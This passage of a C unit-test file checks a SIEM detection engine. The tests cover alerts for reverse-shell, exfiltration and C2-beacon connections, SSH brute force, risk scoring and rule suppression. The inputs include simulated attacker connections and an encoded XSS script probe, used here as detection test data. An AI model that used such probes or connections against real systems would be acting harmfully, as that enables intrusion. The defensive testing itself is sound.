    TEST_ASSERT_EQUAL_INT(1, count_rule("lateral_movement"));
}

void test_reverse_shell_connection_raises_alert(void) {
    event_t e = outbound_conn("poste", "172.18.0.5:4444", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("reverse_shell"));
}

void test_data_exfil_connection_raises_alert(void) {
    event_t e = outbound_conn("poste", "172.18.0.5:9001", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("data_exfil"));
}

void test_ordinary_outbound_connection_no_alert(void) {
    /* Premiere connexion : "jamais vu avant" s'applique forcement (c'est son
     * role). Une connexion deja etablie vers la meme cible, elle, ne doit
     * plus rien lever : ni "nouvelle destination", ni aucune signature de
     * port. */
    event_t first = outbound_conn("poste", "172.18.0.5:80", 1000, 1);
    detection_process_event(eng, &first);
    size_t count_after_first = captured_count;

    event_t e = outbound_conn("poste", "172.18.0.5:80", 2000, 2);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT((int)count_after_first, (int)captured_count);
}

/* --- c2_beacon : connexions repetees vers la meme cible --- */

void test_c2_beacon_raises_one_alert(void) {
    for (int i = 0; i < 6; i++) {
        event_t e = outbound_conn("poste", "172.18.0.5:8080", 1000 + (int64_t)i * 1000, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("c2_beacon"));
}

void test_single_outbound_connection_no_c2_beacon_alert(void) {
    event_t e = outbound_conn("poste", "172.18.0.5:8080", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(0, count_rule("c2_beacon"));
}

/* --- Score de risque par entite (generalise attack_chain) --- */

void test_two_high_severity_alerts_from_the_same_ip_raise_a_risk_incident(void) {
    /* Deux ssh_bruteforce (severite haute) depuis la meme IP, assez vite :
     * aucune des deux seule ne justifie un incident, mais leur cumul si. */
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.7", 1000 + (int64_t)i * 1000, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("risk_incident"));

    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.7", 10000 + (int64_t)i * 1000, 100 + i);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(2, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(1, count_rule("risk_incident"));
}

void test_a_single_alert_never_raises_a_risk_incident_on_its_own(void) {
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.8", 1000 + (int64_t)i * 1000, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("risk_incident"));
}

void test_risk_decays_so_alerts_far_apart_do_not_combine(void) {
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.6", 1000 + (int64_t)i * 1000, i + 1);
        detection_process_event(eng, &e);
    }
    /* 10 minutes plus tard : le risque du premier incident a eu le temps de
     * redescendre a zero, celui-ci ne doit pas s'additionner au precedent. */
    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.6", 605000 + (int64_t)i * 1000, 100 + i);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(2, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("risk_incident"));
}

/* --- Regles de signature chargees depuis des fichiers JSON (pas de C a
 * ecrire pour en ajouter une) --- */

static void write_file(const char *path, const char *content) {
    FILE *f = fopen(path, "w");
    TEST_ASSERT_NOT_NULL(f);
    fputs(content, f);
    fclose(f);
}

void test_detection_load_rules_overrides_web_path_signatures(void) {
    char dir[] = "/tmp/siem_rules_XXXXXX";
    TEST_ASSERT_NOT_NULL(mkdtemp(dir));

    char path[300];
    snprintf(path, sizeof(path), "%s/web_path.json", dir);
    write_file(path, "[{\"rule\": \"custom_marker\", \"severity\": \"high\", \"confidence\": 0.9, "
                     "\"any_of\": [\"xmarkerx\"]}]");

    TEST_ASSERT_EQUAL_INT(0, detection_load_rules(eng, dir));

    event_t e = http_request("203.0.113.9", "/path?x=xmarkerx", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("custom_marker"));
}

void test_detection_load_rules_ignores_a_missing_directory(void) {
    /* Pas de fichiers -> les tables integrees restent en place. */
    TEST_ASSERT_EQUAL_INT(0, detection_load_rules(eng, "/tmp/siem_rules_does_not_exist"));

    event_t e = http_request("203.0.113.9", "/search?q=%3Cscript%3E", 1000, 1);
    detection_process_event(eng, &e);
    TEST_ASSERT_EQUAL_INT(1, count_rule("xss_reflected"));
}

/* --- Liste d'exceptions (suppress.json) : un acteur de confiance (scanner de
 * monitoring, sonde interne...) ne doit plus generer de bruit, sans toucher
 * au reste du moteur. */

void test_detection_load_rules_suppresses_a_specific_rule_for_an_actor(void) {
    char dir[] = "/tmp/siem_rules_XXXXXX";
    TEST_ASSERT_NOT_NULL(mkdtemp(dir));

    char path[300];
    snprintf(path, sizeof(path), "%s/suppress.json", dir);
    write_file(path, "[{\"actor\": \"203.0.113.9\", \"rule\": \"port_scan\"}]");
    TEST_ASSERT_EQUAL_INT(0, detection_load_rules(eng, dir));

    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("port_scan"));
}

void test_detection_load_rules_leaves_other_rules_of_a_suppressed_actor_untouched(void) {
    char dir[] = "/tmp/siem_rules_XXXXXX";
    TEST_ASSERT_NOT_NULL(mkdtemp(dir));

    char path[300];
    snprintf(path, sizeof(path), "%s/suppress.json", dir);
    write_file(path, "[{\"actor\": \"203.0.113.9\", \"rule\": \"port_scan\"}]");
    TEST_ASSERT_EQUAL_INT(0, detection_load_rules(eng, dir));

    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.9", 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
}

void test_detection_load_rules_suppresses_every_rule_for_an_actor_when_rule_is_absent(void) {
    char dir[] = "/tmp/siem_rules_XXXXXX";
    TEST_ASSERT_NOT_NULL(mkdtemp(dir));

    char path[300];
    snprintf(path, sizeof(path), "%s/suppress.json", dir);
    write_file(path, "[{\"actor\": \"203.0.113.9\"}]");
    TEST_ASSERT_EQUAL_INT(0, detection_load_rules(eng, dir));

    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.9", 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, 5000 + (int64_t)i * 200, 100 + i);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("port_scan"));
}

/* Trouve en testant en live (lab Docker) : un port_scan supprime amorcait
 * quand meme attack_chain, parce que la memoire de correlation
 * (last_scan_alert_ms) etait posee sans savoir si raise_alert avait vraiment
 * leve quoi que ce soit. */
void test_a_suppressed_port_scan_does_not_still_trigger_attack_chain(void) {
    char dir[] = "/tmp/siem_rules_XXXXXX";
    TEST_ASSERT_NOT_NULL(mkdtemp(dir));

    char path[300];
    snprintf(path, sizeof(path), "%s/suppress.json", dir);
    write_file(path, "[{\"actor\": \"203.0.113.9\", \"rule\": \"port_scan\"}]");
    TEST_ASSERT_EQUAL_INT(0, detection_load_rules(eng, dir));

    for (int i = 0; i < 10; i++) {
        char target[64];
        snprintf(target, sizeof(target), "cible-ssh:%d", 20 + i);
        event_t e = port_probe("203.0.113.9", target, 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(0, count_rule("port_scan"));

    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("203.0.113.9", 10000 + (int64_t)i * 200, 100 + i);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
    TEST_ASSERT_EQUAL_INT(0, count_rule("attack_chain"));
}

void test_detection_load_rules_does_not_suppress_an_unlisted_actor(void) {
    char dir[] = "/tmp/siem_rules_XXXXXX";
    TEST_ASSERT_NOT_NULL(mkdtemp(dir));

    char path[300];
    snprintf(path, sizeof(path), "%s/suppress.json", dir);
    write_file(path, "[{\"actor\": \"203.0.113.9\"}]");
    TEST_ASSERT_EQUAL_INT(0, detection_load_rules(eng, dir));

    for (int i = 0; i < 5; i++) {
        event_t e = auth_fail("198.51.100.1", 1000 + (int64_t)i * 200, i + 1);
        detection_process_event(eng, &e);
    }
    TEST_ASSERT_EQUAL_INT(1, count_rule("ssh_bruteforce"));
}

int main(void) {
    UNITY_BEGIN();
    RUN_TEST(test_bruteforce_raises_one_alert);
    RUN_TEST(test_below_threshold_no_alert);
    RUN_TEST(test_slow_attempts_no_alert);
    RUN_TEST(test_two_ips_counted_separately);
    RUN_TEST(test_table_full_of_stale_ips_still_tracks_a_fresh_one);
    RUN_TEST(test_portscan_raises_one_alert);
    RUN_TEST(test_same_port_repeated_no_alert);
    RUN_TEST(test_service_response_soon_after_a_scan_raises_service_version_scan);
    RUN_TEST(test_service_response_without_a_recent_scan_raises_nothing);
    RUN_TEST(test_portscan_slow_no_alert);
    RUN_TEST(test_scan_then_bruteforce_is_chained);
    RUN_TEST(test_bruteforce_without_scan_no_chain);
    RUN_TEST(test_scan_then_late_bruteforce_no_chain);
    RUN_TEST(test_alerts_carry_their_mitre_attck_id);
    RUN_TEST(test_unmapped_rule_has_empty_mitre);
    RUN_TEST(test_sqli_login_quote_in_body_raises_alert);
    RUN_TEST(test_ordinary_login_post_no_sqli_login_alert);
    RUN_TEST(test_xss_stored_payload_in_body_raises_alert);
    RUN_TEST(test_xxe_payload_in_body_raises_alert);
    RUN_TEST(test_webshell_upload_in_body_raises_alert);
    RUN_TEST(test_webshell_upload_with_a_long_multipart_preamble_still_raises_alert);
    RUN_TEST(test_ordinary_upload_no_webshell_alert);
    RUN_TEST(test_default_login_credentials_raise_alert);
    RUN_TEST(test_ordinary_credentials_no_default_login_alert);
    RUN_TEST(test_sql_injection_payload_raises_alert);
    RUN_TEST(test_ordinary_request_no_sql_injection_alert);
    RUN_TEST(test_sqli_union_on_a_generic_endpoint_raises_sqli_union);
    RUN_TEST(test_union_on_the_known_vulnerable_endpoint_still_raises_sql_injection);
    RUN_TEST(test_xss_reflected_payload_raises_alert);
    RUN_TEST(test_path_traversal_payload_raises_alert);
    RUN_TEST(test_lfi_null_byte_payload_raises_alert);
    RUN_TEST(test_lfi_obfuscated_traversal_raises_alert);
    RUN_TEST(test_path_traversal_payload_does_not_raise_lfi);
    RUN_TEST(test_ssti_payload_raises_alert);
    RUN_TEST(test_open_redirect_payload_raises_alert);
    RUN_TEST(test_cmd_injection_payload_raises_alert);
    RUN_TEST(test_cmd_injection_encoded_pipe_raises_alert);
    RUN_TEST(test_ordinary_request_no_cmd_injection_alert);
    RUN_TEST(test_root_bruteforce_raises_ssh_root_bruteforce_not_ssh_bruteforce);
    RUN_TEST(test_admin_bruteforce_still_raises_ssh_bruteforce);
    RUN_TEST(test_distinct_usernames_raise_ssh_user_enum);
    RUN_TEST(test_idor_enum_raises_one_alert);
    RUN_TEST(test_idor_enum_also_catches_the_query_string_form);
    RUN_TEST(test_few_distinct_ids_no_idor_enum_alert);
    RUN_TEST(test_repeating_the_same_id_does_not_count_twice);
    RUN_TEST(test_git_dump_payload_raises_alert);
    RUN_TEST(test_backup_hunt_payload_raises_alert);
    RUN_TEST(test_api_enum_payload_raises_alert);
    RUN_TEST(test_web_scan_raises_one_alert);
    RUN_TEST(test_few_distinct_paths_no_web_scan_alert);
    RUN_TEST(test_dir_enum_raises_one_alert_on_a_large_distinct_path_burst);
    RUN_TEST(test_web_scan_sized_burst_does_not_raise_dir_enum);
    RUN_TEST(test_http_login_bruteforce_raises_one_alert);
    RUN_TEST(test_few_login_posts_no_bruteforce_alert);
    RUN_TEST(test_first_execution_of_a_binary_raises_new_process_seen);
    RUN_TEST(test_same_binary_again_does_not_repeat_new_process_seen);
    RUN_TEST(test_first_contact_with_a_destination_raises_new_destination_seen);
    RUN_TEST(test_same_destination_again_does_not_repeat_new_destination_seen);
    RUN_TEST(test_host_recon_cmdline_raises_alert);
    RUN_TEST(test_network_discovery_cmdline_raises_alert);
    RUN_TEST(test_credential_access_cmdline_raises_alert);
    RUN_TEST(test_privilege_escalation_cmdline_raises_alert);
    RUN_TEST(test_defense_evasion_cmdline_raises_alert);
    RUN_TEST(test_suspicious_download_cmdline_raises_alert);
    RUN_TEST(test_persistence_cron_cmdline_raises_alert);
    RUN_TEST(test_ordinary_process_no_postex_alert);
    RUN_TEST(test_lateral_movement_ssh_connection_raises_alert);
    RUN_TEST(test_reverse_shell_connection_raises_alert);
    RUN_TEST(test_data_exfil_connection_raises_alert);
    RUN_TEST(test_ordinary_outbound_connection_no_alert);
    RUN_TEST(test_c2_beacon_raises_one_alert);
    RUN_TEST(test_single_outbound_connection_no_c2_beacon_alert);
    RUN_TEST(test_two_high_severity_alerts_from_the_same_ip_raise_a_risk_incident);
    RUN_TEST(test_a_single_alert_never_raises_a_risk_incident_on_its_own);
    RUN_TEST(test_risk_decays_so_alerts_far_apart_do_not_combine);
    RUN_TEST(test_detection_load_rules_overrides_web_path_signatures);
    RUN_TEST(test_detection_load_rules_ignores_a_missing_directory);
    RUN_TEST(test_detection_load_rules_suppresses_a_specific_rule_for_an_actor);
    RUN_TEST(test_detection_load_rules_leaves_other_rules_of_a_suppressed_actor_untouched);
    RUN_TEST(test_detection_load_rules_suppresses_every_rule_for_an_actor_when_rule_is_absent);
    RUN_TEST(test_a_suppressed_port_scan_does_not_still_trigger_attack_chain);
    RUN_TEST(test_detection_load_rules_does_not_suppress_an_unlisted_actor);
    return UNITY_END();
}
